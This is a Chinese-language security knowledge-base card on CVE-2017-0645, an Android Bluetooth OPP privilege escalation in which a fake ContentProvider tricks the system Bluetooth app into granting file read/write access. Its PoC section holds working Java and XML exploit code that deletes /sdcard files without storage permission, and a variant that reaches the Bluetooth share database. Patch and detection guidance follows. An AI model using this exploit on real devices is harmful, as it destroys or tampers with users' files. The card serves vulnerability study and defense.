---
id: mobile-android-bluetooth-opp-launcher-action-open-fake-provider-grant-uri-escalation
title: CVE-2017-0645 Android 蓝牙 OPP 提权：导出 BluetoothOppLauncherActivity 的 ACTION_OPEN 转发攻击者 URI → 伪造 ContentProvider 给可控 transInfo → openReceivedFile 把 FileProvider URI 读写权限授给任意 mimeType 处理 App，无存储权限即可删改 /sdcard 文件
type: scenario
domain: mobile
path: mobile/android
technique: bluetooth-opp-launcher-fake-provider-grant-uri-permission-escalation
tags:
- android
- bluetooth
- opp
- cve-2017-0645
- exported-activity
- content-provider
- fake-provider
- grant-uri-permission
- fileprovider
- privilege-escalation
- intent
- local
cve:
- CVE-2017-0645
severity: medium
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: AOSP 6.0.1、7.0、7.1.1、7.1.2（原文「Updated AOSP versions」，2017-06 Android 安全公告修复；BugID A-35310991，中危）
verification:
  verified_by: verifier-V1515
  verified_at: '2026-12-22T08:09:36+08:00'
  notes: 已对照原文全文与本地图 01.png（飞去来器流程图）核对：BluetoothOppLauncherActivity ACTION_OPEN 把 getIntent().getData() 转发 BluetoothOppReceiver；Receiver queryRecord(uri) 取 transInfo，inbound+success 时 openReceivedFile；后者用 com.google.android.bluetooth.fileprovider 生成 URI，isRecognizedFileType 后对能处理 mime 的包 grantUriPermission(READ|WRITE) 并 startActivity；恶意 App 伪造 exported Provider(content://fake.bluetooth.provider/btopp/1) 返回可控 transInfo、声明处理 xxx/yyy 的 VIEW Activity，拿到授权 URI 后 delete，未申请存储权限；变体传真实 BluetoothOppProvider URI 获蓝牙共享数据库读写；修复两点与原文一致；affected_versions AOSP 6.0.1/7.0/7.1.1/7.1.2 与原文 Updated AOSP versions 一致；dedup 仅自身与 related（setresult 转授、嵌套 Intent 转发、ACTION_SEND draft 卡），非重复。
url: /docs/mobile/android/mobile-android-bluetooth-opp-launcher-action-open-fake-provider-grant-uri-escalation/
draft: false
kb_aliases:
- CVE-2017-0645
- A-35310991
- BluetoothOppLauncherActivity 提权
- btopp ACTION_OPEN
- 伪造 BluetoothOppProvider
- openReceivedFile grantUriPermission
- 蓝牙 App 提权
- Bluetooth OPP 提权
- 蓝牙共享数据库 读写
---

## 一句话结论

Android 系统蓝牙 App 导出的 `BluetoothOppLauncherActivity` 收到 `android.btopp.intent.action.OPEN` 后，把攻击者传入的 Intent data（URI）转给 `BluetoothOppReceiver`，后者用 `BluetoothOppUtility.queryRecord(context, uri)` 从该 URI 读出传输记录 `transInfo`，再进入 `openReceivedFile(context, transInfo.mFileName, transInfo.mFileType, ...)`：它用蓝牙 App 自带的 FileProvider 为 `mFileName` 生成 content URI，并向**所有能处理该 mimeType 的 Activity 包名** `grantUriPermission(..., READ|WRITE)` 后启动 VIEW——攻击者只需自建一个导出的假 `BluetoothOppProvider` 返回一条 inbound 成功记录（`_DATA` 指向 `/sdcard` 任意文件、`MIMETYPE` 填自定义类型），再声明自己处理该 mimeType，就能「飞去来器」般拿回该文件 URI 的读写授权：未申请任何存储权限即可删除/改写 `/sdcard` 文件（本地提权）。变体：Intent data 直接传真实 `content://com.android.bluetooth.opp/btopp/1` 可获得蓝牙共享数据库的读写权限。

## 原理

- **入口组件暴露**：AOSP 蓝牙 App（`com.android.bluetooth`）的 `BluetoothOppLauncherActivity` 可被第三方应用启动。其 `onCreate` 对 `action == Constants.ACTION_OPEN`（`android.btopp.intent.action.OPEN`）的分支：
  ```java
  Uri uri = getIntent().getData();
  Intent intent1 = new Intent();
  intent1.setAction(action);
  intent1.setClassName(Constants.THIS_PACKAGE_NAME, BluetoothOppReceiver.class.getName());
  intent1.setDataAndNormalize(uri);
  this.sendBroadcast(intent1);
  ```
  即把调用方给的 URI 原样广播给 `BluetoothOppReceiver`——`uri` 完全可控。
- **Receiver 按 URI 查记录**：`BluetoothOppReceiver.onReceive` 对 `ACTION_OPEN`/`ACTION_LIST` 调 `BluetoothOppUtility.queryRecord(context, uri)` 得到 `transInfo`；当 `transInfo.mDirection == DIRECTION_INBOUND && isStatusSuccess(transInfo.mStatus)` 时调用 `BluetoothOppUtility.openReceivedFile(context, transInfo.mFileName, transInfo.mFileType, transInfo.mTimeStamp, uri)`。`uri` 是攻击者提供的，所以 `queryRecord` 的结果（`mFileName`、`mFileType` 等）也完全由攻击者决定。
- **假 Provider 造 transInfo**：攻击者注册一个 `exported=true` 的 ContentProvider（如 `authority = fake.bluetooth.provider`，Uri `content://fake.bluetooth.provider/btopp/1`），按 `BluetoothOppProvider` 的列名返回一行：`_ID=1`、`DIRECTION=DIRECTION_INBOUND`、`TOTAL_BYTES=CURRENT_BYTES=110000`、`TIMESTAMP`、`DESTINATION`、`_DATA=/storage/emulated/0/<目标文件>`、`MIMETYPE=xxx/yyy`、`USER_CONFIRMATION=1`。这样 `transInfo.mFileName` 是任意外部存储路径、`mFileType` 是任意自定义 mime。
- **openReceivedFile 的授权动作**：`new File(fileName)` 存在后，`FileProvider.getUriForFile(context, "com.google.android.bluetooth.fileprovider", f)` 生成 content URI（其 `file_paths.xml` 用 `external-path`，所以 `fileName` 只能指向 `/sdcard` 等外部存储）；`isRecognizedFileType` 通过后构造 `ACTION_VIEW` Intent，`queryIntentActivities(activityIntent, MATCH_DEFAULT_ONLY)` 枚举能处理该 `mimetype` 的 Activity，并对每个命中包名：
  ```java
  context.grantUriPermission(packageName, path,
        Intent.FLAG_GRANT_WRITE_URI_PERMISSION | Intent.FLAG_GRANT_READ_URI_PERMISSION);
  ```
  再给 `activityIntent` 设 READ/WRITE flag 并 `startActivity`。
- **为什么是提权**：执行 grantUriPermission 的是持有 FileProvider 的蓝牙 App（系统特权应用），它把外部存储文件的 URI 读写权限授给了任意「自称能处理该 mimeType」的第三方 App。攻击者 App 在 Manifest 里给一个 Activity 声明 `ACTION_VIEW` + `<data android:mimeType="xxx/yyy">`，就成了命中者——蓝牙 App 主动把带授权的 Intent 发回给攻击者自己的 Activity（原文形容为「飞去来器」），攻击者在 `onCreate` 里 `getContentResolver().delete(getIntent().getData(), null, null)` 即可删除目标 `/sdcard` 文件，或 `openOutputStream` 写入。整个恶意 App 未声明/未申请任何 SD 卡存储权限，故属权限提升。
- **范围限制**：伪造的文件位置受限于 `com.google.android.bluetooth.fileprovider` 的 `file_paths.xml`（`external-path`）——只能指向外部存储（`/sdcard`）下的文件，不能直接指到应用私有目录；所以该漏洞的提权面是外部存储（以及变体的蓝牙数据库）。
- **变体**：Intent 中直接传入真实蓝牙 `BluetoothOppProvider` 的 URI（如 `content://com.android.bluetooth.opp/btopp/1`），可获得对蓝牙共享数据库（btopp）的读写权限（原文结论）。

## 触发条件

- 目标为未打 2017-06 Android 安全补丁的 AOSP 版本（原文 Updated AOSP versions：6.0.1、7.0、7.1.1、7.1.2），即 `BluetoothOppLauncherActivity` 导出且上述流程未修复。
- 攻击者能安装并启动恶意 App，并能显式启动 `com.android.bluetooth` 的 `BluetoothOppLauncherActivity`。
- `/sdcard` 上存在攻击者想删改的目标文件（外部存储路径已知）；恶意 App 可声明处理某个自定义 mimeType 的 VIEW Activity 并注册导出 ContentProvider。
- 变体：目标存在可访问的蓝牙共享数据库记录（btopp）。

## 利用步骤

1. 恶意 App 的 Manifest 声明一个能处理某 filetype 的 Activity：`intent-filter` = `ACTION_VIEW` + `CATEGORY_DEFAULT` + `<data android:mimeType="xxx/yyy"/>`；并注册 `android:exported="true"` 的 `FakeBluetoothOppProvider`（`authorities="fake.bluetooth.provider"`）。
2. 在假 Provider 里填入伪造的传输记录（列名照 `BluetoothOppProvider`）：`_ID=1`、`DIRECTION=DIRECTION_INBOUND`、`TOTAL_BYTES/CURRENT_BYTES=110000`、`TIMESTAMP`、`DESTINATION`、`_DATA=/storage/emulated/0/<目标文件>`、`MIMETYPE=xxx/yyy`、`USER_CONFIRMATION=1`。
3. 构造并发送 Intent：`setComponent(new ComponentName("com.android.bluetooth", "com.android.bluetooth.opp.BluetoothOppLauncherActivity"))`；`setAction(Constants.ACTION_OPEN)`（`android.btopp.intent.action.OPEN`）；`setData(Uri.parse("content://fake.bluetooth.provider/btopp/1"))`；`startActivity(intent)`。
4. 蓝牙 App 链路自动执行：LauncherActivity 转发 URI 广播 → Receiver `queryRecord` 拿到假记录（inbound + success）→ `openReceivedFile` 用蓝牙 FileProvider 生成 URI → 对处理 `xxx/yyy` 的包 `grantUriPermission(READ|WRITE)` → 启动恶意 App 的 `FakeViewActivity`。
5. 恶意 App 在 Activity 的 `onCreate` 里取 `getIntent().getData()`（即被授权的外部存储文件 URI），调用 `getContentResolver().delete(uri, null, null)` 删除文件（原文 PoC 即此），或写内容；恶意 App 全程未申请 SD 卡权限。
6. 变体：把 Intent data 换成 `content://com.android.bluetooth.opp/btopp/1`，获得对蓝牙共享数据库的读写权限。

## PoC

原文图 01（飞去来器流程）：`0. 声明能对 filetype 进行处理 → 1. 伪造 intent data, startActivity → 蓝牙App → 2. 取出 fake intent data 中的 filename, filetype → 3. Grant WR Access / startActivity → 恶意App → 4. 写 filename 指向的文件`。

```xml
<!-- 恶意 App：声明能处理 xxx/yyy 的 Activity，并导出自建 Provider -->
<activity android:name=".FakeViewActivity">
    <intent-filter>
        <action android:name="android.intent.action.VIEW" />
        <category android:name="android.intent.category.DEFAULT" />
        <data android:mimeType="xxx/yyy" />
    </intent-filter>
</activity>
<provider
    android:authorities="fake.bluetooth.provider"
    android:name=".FakeBluetoothOppProvider"
    android:exported="true" />
```

```java
// 1) 往假 Provider 里塞一条伪造的 inbound 成功传输记录（字段照 BluetoothOppProvider / BluetoothShare）
ContentValues values = new ContentValues();
values.put(BluetoothShare._ID, 1);
values.put(BluetoothShare.DIRECTION, BluetoothShare.DIRECTION_INBOUND);
values.put(BluetoothShare.TOTAL_BYTES, 110000);
values.put(BluetoothShare.CURRENT_BYTES, 110000);
values.put(BluetoothShare.TIMESTAMP, 111111);
values.put(BluetoothShare.DESTINATION, "00:10:60:AA:36:F8");
values.put(BluetoothShare._DATA, "/storage/emulated/0/<目标文件>");
values.put(BluetoothShare.MIMETYPE, "xxx/yyy");
values.put(BluetoothShare.USER_CONFIRMATION, 1);
m_contentResolver.insert(BluetoothShare.CONTENT_URI, values); // 指向自建 fake provider

// 2) 启动蓝牙导出的 LauncherActivity，data 指向假 Provider 的记录
Intent intent = new Intent();
intent.setComponent(new ComponentName("com.android.bluetooth",
        "com.android.bluetooth.opp.BluetoothOppLauncherActivity"));
intent.setAction(Constants.ACTION_OPEN); // android.btopp.intent.action.OPEN
intent.setData(Uri.parse("content://fake.bluetooth.provider/btopp/1"));
startActivity(intent);
```

```java
// 3) 恶意 App 收到授权后的 URI，删除 /sdcard 中的目标文件（未申请存储权限）
public class FakeViewActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Uri uri = getIntent().getData();
        getContentResolver().delete(uri, null, null); // 提权：无 SD 卡写权限却可删除
    }
}
```

```text
// 变体：Intent data 直接指向真实蓝牙 OPP Provider
intent.setData(Uri.parse("content://com.android.bluetooth.opp/btopp/1"));
// → 获得对蓝牙共享数据库的读写权限
```

## 变体与关联

- 同族「FileProvider + URI 授权转授」：[[mobile-android-exported-activity-setresult-fileprovider-grant-uri-private-file-read]]、[[mobile-android-intent-redirection-fileprovider-grant-uri-private-file-read]]——那两卡是受害 App 的导出 Activity 把带 `FLAG_GRANT_*` 的 Intent setResult 回传/嵌套转发，借受害者 `root-path` FileProvider 读私有文件；本卡是 AOSP 蓝牙 App 在 `openReceivedFile` 里**主动** `grantUriPermission` 给所有 mimeType 解析者、FileProvider 为 `external-path`，目标是提权删改外部存储（以及蓝牙数据库），触发链/文件范围/被授权方判定均不同。
- 关联系统蓝牙栈漏洞卡：[[mobile-android-bluetooth-cve-2017-0781-btname-remote-name-heap-overflow-callback-hijack]]、[[mobile-android-bluetooth-cve-2017-0785-sdp-continuation-state-stack-leak-base]]（均为蓝牙协议栈远程漏洞；本卡是蓝牙 App 的组件暴露本地提权）。
- 关联组件暴露/伪造 Provider：[[mobile-android-content-provider-path-traversal-file-read-db-download]]（ContentProvider 直接暴露），[[mobile-android-exported-activity-enumerate-unauth-business-function]]（导出组件未鉴权）。
- 边界：打 2017-06 安全补丁后修复两点——① Intent data 必须是 `BluetoothOppProvider` 的 Uri（防伪造）② 撤销向第三方 App 授予读写权限，只授予某个 Activity 只读权限；`file_paths.xml` 为 media/external-path，无法指定应用私有目录；`isRecognizedFileType` 对 mime 有校验（自定义 mime 仍可通过）。

## 检测与防御

- 及时更新 Android 安全补丁（2017-06 公告，CVE-2017-0645）；系统蓝牙 App 的导出组件应 `exported=false` 或校验调用方。
- 修复要点：确保 Intent data 始终为 `BluetoothOppProvider` 的 Uri 以防仿冒；`openReceivedFile` 不要用 `grantUriPermission` 给所有能处理该 mime 的应用发读写权限，仅对单一目标 Activity 授只读。
- 检测：第三方 App 注册自定义 mimeType（如 `xxx/yyy`）的 `ACTION_VIEW` 接收器并同时导出假 `btopp` ContentProvider；蓝牙 App 进程对未知包调用 `grantUriPermission`、启动非系统 VIEW Activity；无存储权限 App 通过 `ContentResolver.delete`/`openOutputStream` 操作 FileProvider URI 指向的 `/sdcard` 文件；logcat 中出现 `ACTION_VIEW intent sent out` / `Grant permissions for any app that can handle a file` 等特征。
- 静态排查：设备补丁级别低于 2017-06；检查 `com.android.bluetooth` 的 `BluetoothOppLauncherActivity` exported 状态与 `openReceivedFile` 的 grant 逻辑。
